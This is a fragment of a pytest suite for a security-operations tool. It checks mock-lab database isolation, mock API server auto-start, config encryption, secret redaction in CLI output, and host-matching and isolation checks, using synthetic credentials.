                "db_password": "real-pg-password",
                "db_ssl_mode": "require",
            },
            profile="default",
            replace=False,
        )
        monkeypatch.setenv("SOCLENS_DB_BACKEND", "postgres")
        monkeypatch.setenv("SOCLENS_DB_DSN", "postgresql+pg8000://env_user:env_pass@127.0.0.1:1/unreachable_db")

        res = mgr.apply_to_profile(runtime=runtime, profile_name="mock-lab", isolate_db=True, switch_profile=True)
        assert res["ok"] is True
        assert get_active_profile_name() == "mock-lab"
        assert runtime.storage.config.backend == "sqlite"
        assert Path(runtime.storage.config.sqlite_path).resolve() == mgr.isolated_db_path.resolve()
        assert runtime.is_mock_db_isolated() is True

        saved_mock = get_profile_settings(profile="mock-lab")
        assert saved_mock.get("db_backend") == "sqlite"
        assert Path(str(saved_mock.get("db_sqlite_path") or "")).resolve() == mgr.isolated_db_path.resolve()
        assert not saved_mock.get("db_host")
        assert not saved_mock.get("db_password")
        assert "soclens_db_backend" not in saved_mock

        # Restoring clears session overrides so env/default Postgres resolution returns cleanly
        rst = mgr.restore_previous_profile(runtime=None, target_profile="default")
        assert rst["profile_name"] == "default"
        restored_cfg = get_database_config(workspace_dir=ws_dir)
        assert restored_cfg.backend == "postgres"
        assert "unreachable_db" in (restored_cfg.dsn or "")
    finally:
        # Clear any lingering session overrides & shutdown clean SQLite runtime
        monkeypatch.delenv("SOCLENS_DB_BACKEND", raising=False)
        monkeypatch.delenv("SOCLENS_DB_DSN", raising=False)
        runtime.cleanup()


def test_postgres_mock_isolation_auto_start_and_source_profile(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    """Verify --source-profile canonical DB keys, Postgres isolated DB mode, auto_start, and launcher --help."""
    import socket
    import subprocess
    from types import SimpleNamespace

    from soclens.core_config.settings import get_profile_settings

    ws_dir = tmp_path / "pg_auto_ws"
    ws_dir.mkdir(parents=True, exist_ok=True)
    custom_src_db = tmp_path / "source_custom.db"
    src_stor = StorageManager(DatabaseConfig(sqlite_path=custom_src_db))
    secrets_meta = _seed_realistic_db(src_stor)
    src_stor.dispose()

    save_profile_settings(
        {
            "db_backend": "sqlite",
            "db_sqlite_path": str(custom_src_db),
        },
        profile="src-canonical",
        replace=True,
    )
    set_active_profile("default")

    # 1. _resolve_source_storage reads canonical db_* keys via --source-profile
    mgr = MockAPIManager(ws_dir)
    gen_res = mgr.generate_from_db(storage=None, source_profile="src-canonical")
    assert gen_res["meta"]["source_mode"] == "database"
    assert gen_res["meta"]["source_counts"]["rf_alerts"] == 1
    assert gen_res["meta"]["audit"]["verified_clean"] is True
    assert gen_res["meta"]["audit"]["leaks_detected"] == 0

    # 2. CLI apply-profile with --pg-db soclens_mock & --auto-start
    monkeypatch.setattr(
        sys,
        "argv",
        [
            "soclens",
            "mock-api",
            "apply-profile",
            "--workspace",
            str(ws_dir),
            "--profile",
            "mock-pg-lab",
            "--rf-port",
            "18463",
            "--s1-port",
            "18464",
            "--pg-host",
            "127.0.0.1",
            "--pg-port",
            "5433",
            "--pg-db",
            "soclens_mock",
            "--pg-user",
            "soclens",
            "--pg-password",
            "synthetic-pg-pass-123",
            "--pg-ssl-mode",
            "disable",
            "--auto-start",
            "--json",
        ],
    )
    cli_main()
    apply_out = json.loads(capsys.readouterr().out)
    assert apply_out["isolated_db_mode"] == "postgres"
    assert apply_out["isolated_pg_db_name"] == "soclens_mock"
    assert apply_out["auto_start"] is True

    pg_prof = get_profile_settings(profile="mock-pg-lab")
    assert pg_prof.get("db_backend") == "postgres"
    assert pg_prof.get("db_name") == "soclens_mock"
    assert pg_prof.get("db_host") == "127.0.0.1"
    assert pg_prof.get("db_port") == "5433"
    assert pg_prof.get("mock_ai_real_data_isolation") == "true"

    # Reload manager to confirm persisted auto_start & isolated_pg_db_name + is_mock_db_isolated PG check
    mgr2 = MockAPIManager(ws_dir)
    assert mgr2.auto_start is True
    assert mgr2.isolated_pg_db_name == "soclens_mock"
    fake_rt_iso = SimpleNamespace(
        storage_error=None,
        mock_api_manager=mgr2,
        storage=SimpleNamespace(config=DatabaseConfig(backend="postgres", database="soclens_mock")),
    )
    fake_rt_real = SimpleNamespace(
        storage_error=None,
        mock_api_manager=mgr2,
        storage=SimpleNamespace(config=DatabaseConfig(backend="postgres", database="soclens")),
    )
    assert WebRuntimeState.is_mock_db_isolated(fake_rt_iso) is True
    assert WebRuntimeState.is_mock_db_isolated(fake_rt_real) is False

    # 3. Auto-start on WebRuntimeState startup + graceful handling if a port is already bound externally
    def _free_port() -> int:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
            sock.bind(("127.0.0.1", 0))
            return int(sock.getsockname()[1])

    p_rf = _free_port()
    p_s1 = _free_port()
    while p_s1 == p_rf:
        p_s1 = _free_port()

    mgr2.configure_endpoints(rf={"port": p_rf}, s1={"port": p_s1})
    mgr2.apply_to_profile(
        None,
        profile_name="mock-sqlite-auto",
        isolate_db=True,
        switch_profile=True,
        start_servers=False,
        auto_start=True,
        rf_url_override=f"http://127.0.0.1:{p_rf}",
        s1_url_override=f"http://127.0.0.1:{p_s1}",
    )

    rt_auto = WebRuntimeState(workspace_dir=ws_dir, admin_enabled=True)
    try:
        assert rt_auto.mock_api_manager.rf_server.is_running is True
        assert rt_auto.mock_api_manager.s1_server.is_running is True
        assert rt_auto.mock_api_manager.rf_server.port == p_rf
        assert rt_auto.mock_api_manager.s1_server.port == p_s1
        rf_cli = rt_auto.get_rf_client()
        assert rf_cli is not None
        rf_items = rf_cli.search_alerts_v3(limit=10).get("data", [])
        assert rf_items
        for tok in secrets_meta["real_tokens"]:
            assert tok.lower() not in json.dumps(rf_items).lower()
    finally:
        rt_auto.cleanup()

    # Simulate already-bound port before WebRuntimeState startup -> must not crash
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as blocker:
        blocker.bind(("127.0.0.1", 0))
        blocker.listen(1)
        busy_rf_port = int(blocker.getsockname()[1])
        fresh_s1_port = _free_port()
        while fresh_s1_port == busy_rf_port:
            fresh_s1_port = _free_port()
        mgr2.configure_endpoints(rf={"port": busy_rf_port}, s1={"port": fresh_s1_port})
        rt_ext = WebRuntimeState(workspace_dir=ws_dir, admin_enabled=True)
        try:
            assert rt_ext.mock_api_manager.rf_server.is_running is False
            assert rt_ext.mock_api_manager.s1_server.is_running is True
        finally:
            rt_ext.cleanup()

    # 4. Linux launcher script exists, parses cleanly, and renders --help
    launcher = Path(__file__).resolve().parent.parent / "scripts" / "launch_postgres_mock_lab.sh"
    assert launcher.is_file()
    res_help = subprocess.run([str(launcher), "--help"], capture_output=True, text=True, check=False)
    assert res_help.returncode == 0
    assert "--setup-only" in res_help.stdout
    assert "--external-pg" in res_help.stdout


def test_mock_rf_playbook_category_alias_routes() -> None:
    """Mock RF server resolves aliased playbook category path slugs (e.g. cyber_vulnerability -> vulnerability)."""
    from soclens.connectors.recorded_future import RecordedFutureClient, RecordedFutureError
    from soclens.mock_lab import MockEndpointConfig, MockRFHTTPServer

    rf_state = {
        "alerts_v3": [],
        "playbook_alerts": {
            "sim-pb-vuln-1": {
                "playbook_alert_id": "sim-pb-vuln-1",
                "category": "cyber_vulnerability",
                "panel_status": {"status": "New", "priority": "High"},
                "panel_evidence_summary": {"screenshots": [{"image_id": "sim-img-v1"}]},
            },
            "sim-pb-dw-1": {
                "playbook_alert_id": "sim-pb-dw-1",
                "category": "dark_web",
                "panel_status": {"status": "New", "priority": "Moderate"},
                "panel_evidence_summary": {"screenshots": [{"image_id": "sim-img-dw1"}]},
            },
            "sim-pb-sm-1": {
                "playbook_alert_id": "sim-pb-sm-1",
                "category": "socmed_impersonation",
                "panel_status": {"status": "New", "priority": "Low"},
                "panel_evidence_summary": {"screenshots": [{"image_id": "sim-img-sm1"}]},
            },
        },
    }
    srv = MockRFHTTPServer(
        MockEndpointConfig(api_token="tok-alias", require_auth=True, latency_ms=0),
        initial_state=rf_state,
    )
    base_url = srv.start()
    try:
        rf = RecordedFutureClient(
            api_token="tok-alias",
            base_url=base_url,
            sandbox_base_url=base_url,
            verify_ssl=False,
        )
        for cat, aid, img in (
            ("cyber_vulnerability", "sim-pb-vuln-1", "sim-img-v1"),
            ("dark_web", "sim-pb-dw-1", "sim-img-dw1"),
            ("socmed_impersonation", "sim-pb-sm-1", "sim-img-sm1"),
        ):
            assert rf.get_playbook_alert(cat, aid)["data"]["playbook_alert_id"] == aid
            assert rf.get_playbook_alert_image(cat, aid, img).startswith(b"\x89PNG\r\n\x1a\n")
        with pytest.raises(RecordedFutureError):
            rf.get_playbook_alert("domain_abuse", "sim-pb-vuln-1")
    finally:
        srv.stop()


def test_mock_api_security_hardening_encrypted_config_host_check_and_cli_redaction(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    """Verify AES-256-GCM config persistence, exact RF host match, and non-secret CLI JSON."""
    from soclens.mock_lab import _EntityPseudonymizer

    # 1. Exact domain/subdomain matching for recordedfuture.com (no substring bypass)
    pseudo = _EntityPseudonymizer(seed="host-check-seed")
    rf_mapped = pseudo.map_url("https://app.recordedfuture.com/live/sc/alerts/abc")
    assert rf_mapped.startswith("https://rf-mock.local/live/alerts/")
    spoofed_mapped = pseudo.map_url("https://recordedfuture.com.attacker.test/login")
    assert not spoofed_mapped.startswith("https://rf-mock.local/")

    # 2. Mock config.json is encrypted at rest and reloads cleanly across instances
    ws_dir = tmp_path / "enc_cfg_ws"
    mgr = MockAPIManager(ws_dir)
    rf_tok = "synthetic-rf-mock-secret-987"
    s1_tok = "synthetic-s1-mock-secret-654"
    mgr.configure_endpoints(rf={"api_token": rf_tok}, s1={"api_token": s1_tok})

    raw_cfg_text = mgr.config_path.read_text(encoding="utf-8")
    assert rf_tok not in raw_cfg_text
    assert s1_tok not in raw_cfg_text
    outer = json.loads(raw_cfg_text)
    assert outer["format"] == "soclens-mock-config-v1"
    assert outer["cipher"] == "AES-256-GCM-SIV"

    reloaded = MockAPIManager(ws_dir)
    assert reloaded.rf_config.api_token == rf_tok
    assert reloaded.s1_config.api_token == s1_tok

    # 3. Legacy plaintext config.json remains readable and upgrades on next save
    legacy_ws = tmp_path / "legacy_cfg_ws"
    legacy_mgr = MockAPIManager(legacy_ws)
    legacy_mgr.mock_dir.mkdir(parents=True, exist_ok=True)
    legacy_mgr.config_path.write_text(
        json.dumps({"rf": {"api_token": "legacy-rf-tok"}, "s1": {"api_token": "legacy-s1-tok"}}),
        encoding="utf-8",
    )
    legacy_loaded = MockAPIManager(legacy_ws)
    assert legacy_loaded.rf_config.api_token == "legacy-rf-tok"
    assert legacy_loaded.s1_config.api_token == "legacy-s1-tok"

    # 4. CLI apply-profile --json omits raw tokens & pg password
    monkeypatch.setattr(
        "soclens.core_config.settings._DEFAULT_SETTINGS_PATH_OVERRIDE",
        tmp_path / "cli_settings.json",
    )
    monkeypatch.setattr(
        sys,
        "argv",
        [
            "soclens",
            "mock-api",
            "apply-profile",
            "--workspace",
            str(ws_dir),
            "--profile",
            "mock-cli-safe",
            "--rf-token",
            rf_tok,
            "--s1-token",
            s1_tok,
            "--pg-db",
            "soclens_mock",
            "--pg-password",
            "synthetic-cli-pg-secret",
            "--json",
        ],
    )
    cli_main()
    out_raw = capsys.readouterr().out
    assert rf_tok not in out_raw
    assert s1_tok not in out_raw
    assert "synthetic-cli-pg-secret" not in out_raw
    out_obj = json.loads(out_raw)
    assert out_obj["rf_token_configured"] is True
    assert out_obj["s1_token_configured"] is True
    assert "rf_api_token" not in out_obj
    assert "s1_api_token" not in out_obj


def test_mock_isolation_splunk_es_client_host_check(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """_get_splunk_es_client checks SplunkESClient.host/client.config without AttributeError."""
    from soclens.connectors.splunk_es import SplunkESClient

    monkeypatch.setattr(
        "soclens.core_config.settings._DEFAULT_SETTINGS_PATH_OVERRIDE",
        tmp_path / "settings.json",
    )
    runtime = WebRuntimeState(workspace_dir=tmp_path, session_state={"preload_alerts": False})
    try:
        save_profile_settings(
            {"mock_ai_real_data_isolation": "true"},
            profile="default",
            replace=False,
        )
        runtime.mock_api_manager.generate_from_db(storage=runtime.storage)
        runtime.mock_api_manager.start(service="both", storage=runtime.storage)
        assert runtime.is_mock_isolation_active() is True

        remote_es = SplunkESClient(
            host="https://splunk-prod.example.com:8089",
            token="remote-tok",
        )
        monkeypatch.setattr(runtime, "get_splunk_es_client", lambda **kw: remote_es)
        pol = runtime.ai_policy_store.load()
        res = runtime.ai_tool_registry.execute(
            "splunk_es_list_notables",
            {"limit": 5},
            mode="full_investigation",
            policy=pol,
        )
        assert res["ok"] is False
        assert "not configured" in str(res.get("error") or "").lower()

        loopback_es = SplunkESClient(
            host="https://127.0.0.1:8089",
            token="loop-tok",
        )
        monkeypatch.setattr(loopback_es, "list_notables", lambda **kw: [{"event_id": "es-sim-1"}])
        monkeypatch.setattr(runtime, "get_splunk_es_client", lambda **kw: loopback_es)
        res_ok = runtime.ai_tool_registry.execute(
            "splunk_es_list_notables",
            {"limit": 5},
            mode="full_investigation",
            policy=pol,
        )
        assert res_ok["ok"] is True
        assert res_ok["result"][0]["event_id"] == "es-sim-1"
    finally:
        runtime.mock_api_manager.stop()
        runtime.cleanup()
